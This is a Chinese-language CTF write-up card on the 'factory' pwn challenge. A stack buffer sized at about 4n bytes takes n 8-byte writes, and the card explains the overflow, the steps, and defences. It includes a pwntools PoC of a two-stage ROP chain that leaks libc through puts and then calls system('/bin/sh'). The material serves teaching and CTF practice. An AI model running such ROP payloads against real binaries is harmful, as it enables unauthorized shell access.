---
id: ctf-pwn-factory-stack-alloc-4n-write-8n-overflow-rop
title: factory 分配题：栈缓冲区按 ~4n 字节 alloca 却写入 n 个 8 字节，取整公式少分配约一半导致栈溢出，ROP 泄 puts 后 ret2libc
type: scenario
domain: ctf
path: ctf/pwn
technique: factory-alloca-4n-element-8n-write-stack-overflow
tags:
- ctf
- pwn
- stack-overflow
- alloca
- integer-mismatch
- rop
- ret2libc
- canary
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1038
  verified_at: '2026-12-10T10:45:02+08:00'
  notes: 已对照原文与全部5图核对；图06 main的n<0x29判断、图08 distribute的v0=0x10*((4n+0x17)/0x10)、v6=&i、循环写n个8字节myread与卡一致；n=26分配112字节写208字节越界96的算术正确；exp的14个1+0x11填充、两阶段puts泄libc与ret2libc与原文一致
url: /docs/ctf/pwn/ctf-pwn-factory-stack-alloc-4n-write-8n-overflow-rop/
draft: false
kb_aliases:
- factory
- 分配大小取整错误栈溢出
- alloca 4n 写入 8n
- 工厂分配 pwn
---

## 一句话结论

 的 factory 题在 `distribute` 里用 `v0 = 0x10 * ((4*n + 0x17) / 0x10)`（约 4n 字节，按 16 取整）计算并 `alloca` 栈缓冲区，却在循环里把 `n` 个 `myread` 的 8 字节返回值写入 `v6[i]`（`v6 = &i`，即写入 8n 字节）；当 n 较大（题限 n < 0x29，exp 取 26）时分配 112 字节、实写 208 字节，约 96 字节栈溢出覆盖返回地址，可先 ROP 调 `puts` 泄露 libc，再第二次溢出 `system("/bin/sh")`。

## 原理

- **size 计算与实际写入宽度不一致**：伪代码中 `v0 = 0x10 * ((4 * n + 0x17) / 0x10uLL)`，即按"每个元素 4 字节 + 少量余量、按 16 对齐"估算分配量；`alloca(v0 & 0xFFF)` 只分配 `v0` 的低 12 位（本题 n ≤ 0x28，v0 不超过 0x100 量级，不会截断）。但缓冲指针 `v6 = &i`（`__int64 *`），循环 `for (i=0; i<n; ++i) { v2=&v6[i]; *v2=myread(); }` 每次写 8 字节，共 8n 字节。以 n=26 为例：`4*26+0x17=127`，`127/16=7`，`v0=112`；实际写入 26*8=208 字节，越界 96 字节。
- **栈布局**：缓冲区起点是局部变量 `i` 的地址（`v6 = &i`），数组向高地址增长，先覆盖相邻局部变量（含保存的 canary 副本 `v7` 等），继续覆盖保存的 rbp/返回地址；函数开头 `v7 = __readfsqword(0x28)` 保存 canary、结尾 `return __readfsqword(0x28) ^ v7`，溢出的写入值与 canary 检查/返回值存在交互（原文 exp 在 ROP 前先填充 14 个 1 和一个 0x11，未展开解释，复现时需按实际二进制核对栈布局）。
- **限制与突破**：main 要求 `n < 0x29` 才进入 `distribute()`，因此不能靠超大 n 直接溢出到任意深度；n=26~40 区间内分配量仍是 ~4n、写入 8n，越界长度足够覆盖返回地址，exp 用 26。
- **两阶段 ROP**：静态非 PIE（exp 中固定 `pop_rdi=0x401563`），一阶段用 `pop rdi; got['puts']` 调 `plt['puts']` 泄 libc 地址，返回到程序入口再次进入；二阶段用 libc 偏移算 `system` 与 `"/bin/sh"`，`pop rdi; binsh; system` 拿 shell。
- **根因归类**：这是"分配表达式按错误元素宽度/取整方式计算大小"的典型整型-尺寸不一致（size mismatch）漏洞——分配侧假设元素 4 字节并按 16 字节取整，写入侧使用 8 字节元素，两者不一致导致少分配。

## 触发条件

- CTF 题目二进制 `factory`：`distribute()` 以取整公式分配栈缓冲区、按 8 字节元素写入 n 个输入；`n < 0x29`。
- 输入长度可控（`myread()` 返回 64 位整数并写入数组），攻击者可提供任意 ROP 链数值。
- 二进制静态编译、无 PIE（可直接用代码段 gadget 与 GOT/PLT），且 libc 版本已知（由 puts 泄露算出）。
- 栈保护/栈布局与 exp 匹配（exp 的填充序列与 canary 处理需按目标二进制校准）。

## 利用步骤

1. 输入 `n=26` 进入 `distribute()`；按栈布局先填充若干 8 字节值（exp 为 14 个 1 与 1 个 0x11），把缓冲区写到返回地址位置。
2. 一阶段 ROP：布置 `pop rdi; ret` → `got['puts']` → `plt['puts']` → 返回 `0x40148f`（再次进入主流程）→ 原 `got['puts']`，让程序把 puts 的真实地址打印出来后回到可再次利用的入口。
3. 接收泄露地址，减去 libc 中 puts 偏移得到 libc 基址，计算 `system` 与 `/bin/sh` 地址。
4. 再次输入 n=26 并布置二阶段 ROP：`pop rdi; ret` → `/bin/sh` → `0x4014f5`（对齐/调用点）→ `system`。
5. 程序返回时执行 `system("/bin/sh")`，取得 shell。

## PoC

原文 exp 关键片段（Python + pwntools 伪代码，未执行）：

```python
n = 26
pop_rdi = 0x401563
# 一阶段：泄 puts
for _ in range(0xe): fill(1)
fill(17)
fill(pop_rdi); fill(pop_rdi); fill(pop_rdi); fill(pop_rdi)
fill(elf.got['puts']); fill(elf.plt['puts']); fill(0x40148f); fill(elf.got['puts'])
puts_addr = u64(r(7)[:-1].ljust(8, b'\x00'))
lb = puts_addr - 0x84420
binsh, system = lb + 0x1b45bd, lb + 0x52290

# 二阶段：system("/bin/sh")
r(); sl(tb(n))
for _ in range(0xe): fill(1)
fill(17)
fill(pop_rdi); fill(pop_rdi); fill(pop_rdi); fill(pop_rdi)
fill(binsh); fill(0x4014f5); fill(system)
```

```text
分配公式：v0 = 0x10 * ((4*n + 0x17) / 0x10)   # n=26 -> 112 字节
实际写入：n * 8 = 208 字节                      # 越界 96 字节覆盖返回地址
```

## 变体与关联

- 同类"size 计算与写入宽度不一致"模式：分配按 4 字节元素/取整公式、写入按 8 字节；审计中等价于 `malloc(n*sizeof(int))` 后按 `long` 写入，或长度按 `len/4*3` 计算后解码补全多写（参见堆利用中 Base64 长度取整类卡，如 [[ctf-pwn-base64-decode-len-rounding-chunk-overlap-freehook]] 的堆版本）。
- 与常规 canary 绕过/ROP 卡的关系：本卡的价值在漏洞点（取整公式少分配），ROP 部分为栈题通用两阶段 leak+ret2libc；canary 交互需按实际二进制核对，原文未展开。
- 关联同批 卡：[[ctf-pwn-vm-syscall-opcode-stack-leak-61byte-orw]]（vmcode，已存在）、[[pentest-privilege-escalation-writable-sbin-poweroff-shutdown-hijack]]（kno_puts）、[[ctf-pwn-kernel-notes-leak-uffd-fake-tty-krop]]（kno_puts revenge）。

## 检测与防御

- 开发侧：分配表达式必须与写入元素宽度一致（`n * sizeof(T)`），避免"4 字节估算 + 8 字节写入"或用浮点/取整公式估算长度；启用 `-fstack-protector-all`、FORTIFY、PIE 与 RELRO 可显著提高该题式溢出的利用门槛。
- 审计模式：搜索 `alloca`/`malloc` 的大小表达式与随后写入的元素类型是否匹配；特别关注 `(a*n+c)/d` 形式的取整计算。
- CTF 防护思路：开启 canary 时需先解决泄漏/覆盖问题；本卡 exp 的填充序列依赖具体栈帧，换编译选项后需重新测算。
